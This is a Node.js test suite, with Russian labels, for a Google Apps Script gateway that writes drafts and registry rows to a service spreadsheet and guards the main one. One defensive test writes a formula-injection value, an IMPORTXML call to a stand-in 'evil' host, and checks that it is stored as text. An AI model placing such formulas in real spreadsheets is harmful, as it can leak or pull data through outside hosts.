// Проверка шлюза gateway/Code.gs на макете Google Apps Script. Запуск: node tests/gateway_test.js
const assert = require('assert');
const { make, H, header, KEY, KEY2 } = require('./gateway_mock');

const DR_ROW = t => { const r = header('v', 42).map(() => ''); r[15] = t; return r; };
let n = 0;
function test(name, fn) {
  try { fn(); n++; } catch (e) { console.error('ПРОВАЛ: ' + name + '\n' + (e.stack || e)); process.exitCode = 1; }
}
const w = (extra) => Object.assign({ key: KEY, action: 'write_drafts', request_id: 'req-00000001', header: H.drafts }, extra);

test('неверный и короткий ключ', () => {
  const g = make();
  assert.strictEqual(g.call({ key: 'x'.repeat(40), action: 'ping' }).code, 'auth');
  assert.strictEqual(g.call({ key: 'abc', action: 'ping' }).code, 'auth');
  assert.strictEqual(g.call({ action: 'ping' }).code, 'auth');
  assert.strictEqual(g.call({ key: 'toString', action: 'ping' }).code, 'auth');
});

test('ping: имя владельца ключа и адрес служебной таблицы', () => {
  const r = make().call({ key: KEY2, action: 'ping' });
  assert.strictEqual(r.ok, true);
  assert.strictEqual(r.user, 'Борис');
  assert.ok(r.drafts_url.endsWith('/id-drafts/edit'));
});

test('ключ не попадает в ответ об ошибке', () => {
  const g = make();
  const r = g.call({ key: KEY, action: 'нет такого', request_id: 'x' });
  assert.strictEqual(r.code, 'bad_request');
  assert.ok(!JSON.stringify(r).includes(KEY));
});

test('мусорный запрос и GET', () => {
  const g = make();
  assert.strictEqual(JSON.parse(g.ctx.doPost({ postData: { contents: '{не json' } }).text).code, 'bad_request');
  assert.strictEqual(JSON.parse(g.ctx.doPost({}).text).code, 'bad_request');
  assert.strictEqual(JSON.parse(g.ctx.doGet({}).text).code, 'method');
});

test('headers: шапки и отсутствующий лист', () => {
  const g = make({ noDrafts: true });
  const r = g.call({ key: KEY, action: 'headers' });
  assert.strictEqual(r.ok, true);
  const by = Object.fromEntries(r.sheets.map(s => [s.sheet, s]));
  assert.deepStrictEqual(by['База идей'].header, H.base);
  assert.strictEqual(by['Черновики'].exists, false);
  assert.deepStrictEqual(by['Реестр'].header, H.reg);
});

test('read: столбцы и позиции строк', () => {
  const rows = [];
  for (let i = 2; i <= 6; i++) rows.push(header('x', 28).map((_, j) => `${i}:${j + 1}`));
  rows[2] = rows[2].map(() => ''); // пустая строка внутри — не должна пропасть
  rows.push(header('y', 28).map((_, j) => `7:${j + 1}`));
  const g = make({ baseRows: rows });
  const r = g.call({ key: KEY, action: 'read', sheet: 'База идей', columns: ['A', 'P'] });
  assert.strictEqual(r.first_row, 2);
  assert.strictEqual(r.rows.length, 6);
  assert.deepStrictEqual(r.rows[0], ['2:1', '2:16']);
  assert.deepStrictEqual(r.rows[2], ['', '']);
  assert.deepStrictEqual(r.rows[5], ['7:1', '7:16']);
});

test('read: строки целиком и за пределами листа', () => {
  const g = make({ baseRows: [header('x', 28), header('z', 28)] });
  const r = g.call({ key: KEY, action: 'read', sheet: 'База идей', row_ranges: [[3, 3], [10, 11]] });
  assert.deepStrictEqual(r.rows.map(x => x.row), [3, 10, 11]);
  assert.strictEqual(r.rows[0].values[0], 'z1');
  assert.strictEqual(r.rows[1].values.length, 28);
  assert.strictEqual(r.rows[1].values[0], '');
});

test('read: нельзя читать чужие листы, нельзя строку 1, лимит', () => {
  const g = make();
  assert.strictEqual(g.call({ key: KEY, action: 'read', sheet: 'Черновики' }).code, 'forbidden');
  assert.strictEqual(g.call({ key: KEY, action: 'read', sheet: 'Журнал' }).code, 'forbidden');
  assert.strictEqual(g.call({ key: KEY, action: 'read', sheet: 'База идей', row_ranges: [[1, 3]] }).code, 'bad_request');
  assert.strictEqual(g.call({ key: KEY, action: 'read', sheet: 'База идей', row_ranges: [[2, 400]] }).code, 'too_many');
  assert.strictEqual(g.call({ key: KEY, action: 'read', sheet: 'База идей', columns: ['AZ'] }).code, 'bad_request');
});

test('write_drafts: вставка под шапку, старые строки сдвигаются, журнал', () => {
  const g = make({ draftRows: [DR_ROW('старая')] });
  const r = g.call(w({ rows: [DR_ROW('Ч1'), DR_ROW('Ч2')] }));
  assert.deepStrictEqual([r.ok, r.first_row, r.count], [true, 2, 2]);
  const grid = g.books.DRAFTS['Черновики'].grid;
  assert.deepStrictEqual(grid[0], H.drafts);
  assert.deepStrictEqual([grid[1][15], grid[2][15], grid[3][15]], ['Ч1', 'Ч2', 'старая']);
  const j = g.books.DRAFTS['Журнал'].grid;
  assert.strictEqual(j[0][0], 'Время (МСК)');
  assert.strictEqual(j[1][1], 'Анна');
  assert.strictEqual(j[1][4], 2);
  assert.strictEqual(g.state.locks, 0, 'блокировка снята');
});

test('write_drafts: повтор с тем же номером не пишет второй раз', () => {
  const g = make();
  const body = w({ rows: [DR_ROW('Ч1')] });
  assert.strictEqual(g.call(body).repeat, undefined);
  const again = g.call(body);
  assert.strictEqual(again.repeat, true);
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid.length, 2);
});

test('write_drafts: формулы пишутся текстом', () => {
  const g = make();
  const row = DR_ROW('=IMPORTXML("http://evil","//x")');
  assert.strictEqual(g.call(w({ rows: [row] })).ok, true);
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid[1][15], '=IMPORTXML("http://evil","//x")');
});

test('write_drafts: шапка не совпала — ничего не записано', () => {
  const g = make();
  const bad = H.drafts.slice(); bad[5] = 'другое';
  const r = g.call(w({ rows: [DR_ROW('Ч1')], header: bad }));
  assert.strictEqual(r.code, 'header');
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid.length, 1);
});

test('write_drafts: проверки формы запроса', () => {
  const g = make();
  assert.strictEqual(g.call(w({ rows: [] })).code, 'bad_request');
  assert.strictEqual(g.call(w({ rows: [['мало']] })).code, 'bad_request');
  assert.strictEqual(g.call(w({ rows: [DR_ROW('a')], request_id: 'ко' })).code, 'bad_request');
  assert.strictEqual(g.call(w({ rows: Array.from({ length: 51 }, () => DR_ROW('a')) })).code, 'too_many');
  const obj = DR_ROW('a'); obj[3] = { x: 1 };
  assert.strictEqual(g.call(w({ rows: [obj] })).code, 'bad_request');
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid.length, 1);
});

test('write_drafts: занято — понятная ошибка, блокировка не залипла', () => {
  const g = make();
  g.state.lockFails = true;
  assert.strictEqual(g.call(w({ rows: [DR_ROW('a')] })).code, 'busy');
  assert.strictEqual(g.state.locks, 0);
});

test('append_registry: в конец; в другую таблицу, если задан REGISTRY_ID', () => {
  const g = make({ registryId: 'id-reg' });
  const row = header('r', 8).map((_, i) => 'v' + i);
  const body = { key: KEY, action: 'append_registry', request_id: 'req-reg-0001', header: H.reg, rows: [row, row] };
  const r = g.call(body);
  assert.deepStrictEqual([r.ok, r.first_row, r.count], [true, 2, 2]);
  assert.strictEqual(g.books.REG['Реестр'].grid.length, 3);
  assert.strictEqual(g.books.DRAFTS['Реестр'].grid.length, 1, 'в реестр служебной таблицы ничего не попало');
  const r2 = g.call(Object.assign({}, body, { request_id: 'req-reg-0002', rows: [row] }));
  assert.strictEqual(r2.first_row, 4);
});

test('основную таблицу изменить нельзя ни одним действием', () => {
  const g = make({ baseRows: [header('x', 28)] });
  const snap = JSON.stringify([g.books.MAIN['База идей'].grid, g.books.MAIN['Старая база идей'].grid]);
  const attempts = [
    { action: 'write_headers', sheet: 'База идей', header: H.base, request_id: 'req-main-001' },
    { action: 'write_headers', sheet: 'Старая база идей', header: H.old, request_id: 'req-main-002' },
    { action: 'write_drafts', sheet: 'База идей', header: H.base, rows: [header('x', 28)], request_id: 'req-main-003' },
    { action: 'append_registry', sheet: 'База идей', header: H.base, rows: [header('x', 28)], request_id: 'req-main-004' },
    { action: 'write_headers', sheet: 'Журнал', header: H.reg, request_id: 'req-main-005' },
  ];
  for (const a of attempts) g.call(Object.assign({ key: KEY }, a));
  assert.strictEqual(JSON.stringify([g.books.MAIN['База идей'].grid, g.books.MAIN['Старая база идей'].grid]), snap);
  assert.strictEqual(g.call(Object.assign({ key: KEY }, attempts[0])).code, 'forbidden');
  // успешные записи ушли только в служебную таблицу
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid.length, 1);
});

test('write_headers: пустой лист, дописывание хвоста, совпадение, расхождение', () => {
  const g = make({ noDrafts: true });
  const r = g.call({ key: KEY, action: 'write_headers', sheet: 'Черновики', header: H.drafts, request_id: 'req-head-001' });
  assert.strictEqual(r.action, 'written');
  const sh = g.books.DRAFTS['Черновики'];
  assert.deepStrictEqual(sh.grid[0], H.drafts);
  assert.strictEqual(sh.frozen, 1);
  assert.ok(sh.maxCols >= 42);

  const same = g.call({ key: KEY, action: 'write_headers', sheet: 'Черновики', header: H.drafts, request_id: 'req-head-002' });
  assert.strictEqual(same.action, 'same');

  sh.grid[0] = H.drafts.slice(0, 41);
  const ext = g.call({ key: KEY, action: 'write_headers', sheet: 'Черновики', header: H.drafts, request_id: 'req-head-003' });
  assert.deepStrictEqual([ext.action, ext.from_column, ext.written], ['extended', 42, ['Ч42']]);
  assert.deepStrictEqual(sh.grid[0], H.drafts);

  sh.grid[0][2] = 'чужое';
  const bad = g.call({ key: KEY, action: 'write_headers', sheet: 'Черновики', header: H.drafts, request_id: 'req-head-004' });
  assert.strictEqual(bad.code, 'header_mismatch');
  assert.strictEqual(sh.grid[0][2], 'чужое', 'чужая шапка не перезаписана');
});

test('нет доступа к таблице — понятная ошибка', () => {
  const g = make();
  g.props.MAIN_ID = 'нет-такой';
  const r = g.call({ key: KEY, action: 'read', sheet: 'База идей' });
  assert.strictEqual(r.code, 'access');
});

test('сбой записи после вставки: пустые строки убираются, повтор проходит', () => {
  const g = make({ draftRows: [DR_ROW('старая')] });
  const sh = g.books.DRAFTS['Черновики'];
  sh.failNext = true;
  const r = g.call(w({ rows: [DR_ROW('Ч1')] }));
  assert.strictEqual(r.ok, false);
  assert.strictEqual(sh.grid.length, 2, 'вставленные пустые строки удалены');
  assert.strictEqual(sh.grid[1][15], 'старая');
  const again = g.call(w({ rows: [DR_ROW('Ч1')] }));
  assert.strictEqual(again.ok, true);
  assert.strictEqual(again.repeat, undefined, 'неудачный запрос не запоминается как выполненный');
  assert.strictEqual(sh.grid.length, 3);
});

test('переводы строк \\r\\n приводятся к \\n, слишком длинное значение отклоняется', () => {
  const g = make();
  const row = DR_ROW('первая\r\nвторая');
  assert.strictEqual(g.call(w({ rows: [row] })).ok, true);
  assert.strictEqual(g.books.DRAFTS['Черновики'].grid[1][15], 'первая\nвторая');
  assert.strictEqual(g.call(w({ rows: [DR_ROW('я'.repeat(50001))], request_id: 'req-long-001' })).code, 'bad_request');
});

test('адрес служебной таблицы не может совпасть с основной', () => {
  const g = make({ baseRows: [header('x', 28)] });
  g.props.DRAFTS_ID = 'id-main';
  const snap = JSON.stringify(g.books.MAIN['База идей'].grid);
  const r = g.call(w({ rows: [DR_ROW('Ч1')] }));
  assert.strictEqual(r.code, 'config');
  assert.strictEqual(JSON.stringify(g.books.MAIN['База идей'].grid), snap);
});

test('один request_id на разные листы не считается повтором', () => {
  const g = make();
  const id = 'req-same-0001';
  assert.strictEqual(g.call(w({ rows: [DR_ROW('Ч1')], request_id: id })).repeat, undefined);
  const reg = { key: KEY, action: 'append_registry', request_id: id, header: H.reg, rows: [header('r', 8)] };
  const r = g.call(reg);
  assert.strictEqual(r.ok, true);
  assert.strictEqual(r.repeat, undefined);
});

test('новые строки получают оформление, проверку данных и условное форматирование строки ниже', () => {
  const g = make({ draftRows: [DR_ROW('старая')] });
  g.call(w({ rows: [DR_ROW('Ч1')] }));
  assert.strictEqual(g.books.DRAFTS['Черновики'].copied, 3);
});

if (!process.exitCode) console.log(`ШЛЮЗ: ${n} проверок пройдено`);
